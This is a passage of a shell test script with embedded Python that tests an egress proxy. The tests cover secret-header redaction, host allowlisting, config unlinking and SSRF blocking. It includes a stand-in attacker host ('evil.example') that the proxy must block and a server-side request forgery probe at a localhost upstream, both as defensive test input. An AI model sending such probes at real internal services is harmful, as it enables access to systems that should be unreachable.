    assert "hdr-secret-never-log" not in raw_log, "Authorization header leaked into egress.log!"
    assert "query-secret-never-log" not in raw_log, "query string leaked into egress.log!"

    entries = [json.loads(line) for line in raw_log.strip().splitlines()]
    blocked_hosts = {(e["host"], e["reason"]) for e in entries if e["action"] == "blocked"}
    assert ("evil.example", "host not in ALLOW_HOSTS") in blocked_hosts, blocked_hosts
    assert ("blocked-tls.example", "host not in ALLOW_HOSTS") in blocked_hosts, blocked_hosts
    assert ("localhost", "port not allowed") in blocked_hosts, blocked_hosts
    assert ("allowed-only.test", "host not in SECRET_HEADERS") in blocked_hosts, blocked_hosts
finally:
    srv.shutdown()
    upstream.shutdown()
    upstream.server_close()

# 5. Live CLI subprocess test: starts proxy process, verifies config unlinked immediately and responds on port
def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]

p_port = free_port()
g_port = free_port()
cli_cfg = os.path.join(work, "cli-config.json")
cli_log = os.path.join(work, "cli-egress.log")
with open(cli_cfg, "w") as f:
    json.dump(
        {
            "allow_hosts": ["github.com"],
            "secret_headers": {},
            "log_path": cli_log,
            "listen_host": "127.0.0.1",
            "proxy_port": p_port,
            "gateway_port": g_port,
        },
        f,
    )
proc = subprocess.Popen([sys.executable, proxy_path, cli_cfg])
try:
    deadline = time.time() + 5.0
    ready = False
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", p_port), timeout=0.2):
                ready = True
                break
        except OSError:
            time.sleep(0.05)
    assert ready, "CLI proxy failed to bind within 5s"
    assert not os.path.exists(cli_cfg), "CLI proxy did not unlink config.json before listening"
    c = http.client.HTTPConnection("127.0.0.1", p_port, timeout=5)
    c.request("GET", "http://blocked-cli.example/")
    r = c.getresponse()
    r.read()
    c.close()
    assert r.status == 403
    # Live SSRF check (default mode without --allow-loopback-upstream): even if localhost were allowed,
    # resolved loopback IP must be blocked with 403.
finally:
    proc.terminate()
    proc.wait(timeout=5)

# 6. Live SSRF defense test: default mode (no --allow-loopback-upstream) blocks localhost even when allowlisted
ssrf_cfg = os.path.join(work, "ssrf-config.json")
ssrf_log = os.path.join(work, "ssrf-egress.log")
with open(ssrf_cfg, "w") as f:
    json.dump(
        {
            "allow_hosts": ["localhost"],
            "secret_headers": {},
            "log_path": ssrf_log,
            "listen_host": "127.0.0.1",
            "proxy_port": 0,
            "gateway_port": 0,
            "allowed_connect_ports": [80, 443, upstream_port],
        },
        f,
    )
ssrf_srv = mod.EgressProxyServer(mod.load_and_unlink_config(ssrf_cfg, allow_loopback_upstream=False))
ssrf_port = ssrf_srv.proxy_server.server_address[1]
ssrf_srv.start_background()
try:
    c = http.client.HTTPConnection("127.0.0.1", ssrf_port, timeout=5)
    c.request("GET", f"http://localhost:{upstream_port}/ssrf-test", headers={"Host": f"localhost:{upstream_port}"})
    r = c.getresponse()
    r.read()
    c.close()
    assert r.status == 403, f"expected 403 for SSRF loopback block, got {r.status}"
    with open(ssrf_log, "r", encoding="utf-8") as fh:
        ssrf_entries = [json.loads(line) for line in fh.read().strip().splitlines()]
    assert any(e["action"] == "blocked" and e["reason"] == "blocked upstream IP" for e in ssrf_entries), ssrf_entries
finally:
    ssrf_srv.shutdown()
PYEOF
  then
    ok "images/zbx-egress-proxy.py unit & live proxy/gateway tests pass"
  else
    fail "images/zbx-egress-proxy.py unit & live proxy/gateway tests failed"
  fi
fi

printf '\nPassed: %d, Failed: %d\n' "$PASS" "$FAIL"
(( FAIL == 0 ))
